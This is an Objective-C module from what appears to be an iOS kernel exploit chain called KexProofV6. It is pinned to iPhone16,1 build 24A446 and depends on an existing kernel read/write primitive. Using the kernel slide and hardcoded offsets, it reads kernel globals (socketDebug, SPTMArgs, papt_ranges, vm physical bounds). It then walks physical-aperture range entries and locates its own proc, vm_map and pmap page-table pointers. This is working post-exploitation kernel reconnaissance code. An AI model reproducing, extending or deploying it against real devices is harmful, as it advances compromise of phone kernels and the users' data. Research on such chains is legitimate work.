// Sources/Modules/KPStage3PAPTCarrierModule.m
#import "KPStage3PAPTCarrierModule.h"
#import "KPStage3KernelHelpers.h"

#import <UIKit/UIKit.h>

@interface KPStage3PAPTCarrierModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@end

@implementation KPStage3PAPTCarrierModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"stage3.branch_b.papt_socket";
        _title = @"PAPT & Socket Carrier Probe (KRW)";
        _subtitle = @"Branch B1: inspect papt_ranges, socketDebug, SPTMArgs and pmap aperture";
        _icon = @"network";
        _section = KPTestSectionStage3BranchB;
    }
    return self;
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV6 · Stage 3 Branch B1: PAPT & Socket Carrier Inspection ===\n"];

    NSString *machine = KPS3SysctlString("hw.machine");
    NSString *build = KPS3SysctlString("kern.osversion");
    if (![machine isEqualToString:@"iPhone16,1"] || ![build isEqualToString:@"24A446"]) {
        [report appendString:@"SKIP: Profile table is pinned to iPhone16,1 / 24A446.\nVERDICT: TARGET_MISMATCH\n"];
        return report;
    }
    if (!krw_is_ready()) {
        [report appendString:@"BLOCKED: KRW is not initialized. Tap 'Terminus KRW' first.\nVERDICT: KRW_NOT_READY\n"];
        return report;
    }

    uint64_t slide = krw_info().kernelSlide;
    BOOL bulkActive = KPS3BeginBulkSession(report);
    [report appendFormat:@"Read transport: %@\n",
     bulkActive ? @"bulk_ack_cache (16B)" : @"sealed_read (ANE)"];

    @try {
        uint32_t sockDbg = 0, paptCount = 0;
        uint64_t sptmArgsPtr = 0, paptTablePtr = 0;
        uint64_t vmFirstPhys = 0, vmLastPhys = 0, vmFirstPPN = 0, pmapPages = 0;

        KPRead32(KP24A446SocketDebugUnslid + slide, &sockDbg);
        KPRead64(KP24A446SPTMArgsPtrUnslid + slide, &sptmArgsPtr);
        KPRead64(KP24A446PAPTRangesUnslid + slide, &paptTablePtr);
        KPRead32(KP24A446PAPTRangeCountUnslid + slide, &paptCount);
        KPRead64(KP24A446VMFirstPhysUnslid + slide, &vmFirstPhys);
        KPRead64(KP24A446VMLastPhysUnslid + slide, &vmLastPhys);
        KPRead64(KP24A446VMFirstPhysPPNUnslid + slide, &vmFirstPPN);
        KPRead64(KP24A446PmapPagesUnslid + slide, &pmapPages);

        [report appendFormat:@"socketDebug = %u\n", sockDbg];
        [report appendFormat:@"SPTMArgs ptr = 0x%016llx\n", (unsigned long long)sptmArgsPtr];
        [report appendFormat:@"XNU papt_ranges = 0x%016llx (count=%u)\n",
         (unsigned long long)paptTablePtr, paptCount];
        [report appendFormat:@"vm_first_phys=0x%llx vm_last_phys=0x%llx ppn=0x%llx pmap_pages=0x%llx\n",
         (unsigned long long)vmFirstPhys, (unsigned long long)vmLastPhys,
         (unsigned long long)vmFirstPPN, (unsigned long long)pmapPages];

        uint64_t paptTable = KPStripKernelPtr39(paptTablePtr);
        if (KPIsKernelPtr39(paptTable) && paptCount > 0 && paptCount <= 512) {
            uint32_t sampleCount = paptCount < 4 ? paptCount : 4;
            for (uint32_t i = 0; i < sampleCount; i++) {
                uint64_t entry = paptTable + (uint64_t)i * 24ULL;
                uint64_t physBase = 0, spanSize = 0, flags = 0;
                if (!KPRead64(entry, &physBase) ||
                    !KPRead64(entry + 8, &spanSize) ||
                    !KPRead64(entry + 16, &flags)) {
                    [report appendFormat:@"  papt[%u]: read failed\n", i];
                    break;
                }
                [report appendFormat:@"  papt[%u]: phys=0x%016llx size=0x%llx flags=0x%llx\n",
                 i, (unsigned long long)physBase, (unsigned long long)spanSize, (unsigned long long)flags];
            }
            if (paptCount > sampleCount) {
                [report appendFormat:@"  ... (%u of %u ranges sampled)\n", sampleCount, paptCount];
            }
        } else {
            [report appendString:@"  papt_ranges pointer/count outside safe XNU inspection range\n"];
        }

        uint64_t selfProc = KPFindSelfProc24A446(slide, report);
        if (selfProc) {
            uint64_t rawFd = 0, rawMap = 0, rawPmap = 0;
            uint64_t tte = 0, ttep = 0;
            KPRead64(selfProc + KP24A446ProcFdOffset, &rawFd);
            KPRead64(selfProc + KP24A446ProcTaskOffset + KP24A446TaskMapOffset, &rawMap);
            uint64_t map = KPStripKernelPtr39(rawMap);
            if (KPIsKernelPtr39(map)) {
                KPRead64(map + KP24A446VMMapPmapOffset, &rawPmap);
                uint64_t pmap = KPStripKernelPtr39(rawPmap);
                if (KPIsKernelPtr39(pmap)) {
                    KPRead64(pmap, &tte);
                    KPRead64(pmap + 8, &ttep);
                }
            }
            [report appendFormat:@"self proc=0x%016llx p_fd(raw)=0x%016llx map=0x%016llx pmap=0x%016llx\n",
             (unsigned long long)selfProc, (unsigned long long)rawFd,
             (unsigned long long)map, (unsigned long long)KPStripKernelPtr39(rawPmap)];
            [report appendFormat:@"  pmap tte(raw)=0x%016llx ttep=0x%016llx\n",
             (unsigned long long)tte, (unsigned long long)ttep];
        }

        [report appendString:@"Note: SPTM VA 0xfffffff027101b80 intentionally skipped (EL1 read protected).\n"];
        [report appendFormat:@"\nVERDICT: %@\n",
         (paptCount > 0 && paptTable != 0) ? @"PAPT_LAYOUT_INSPECTED" : @"PAPT_READ_FAIL"];
    } @finally {
        KPS3EndBulkSession(bulkActive, report);
    }
    return report;
}

@end
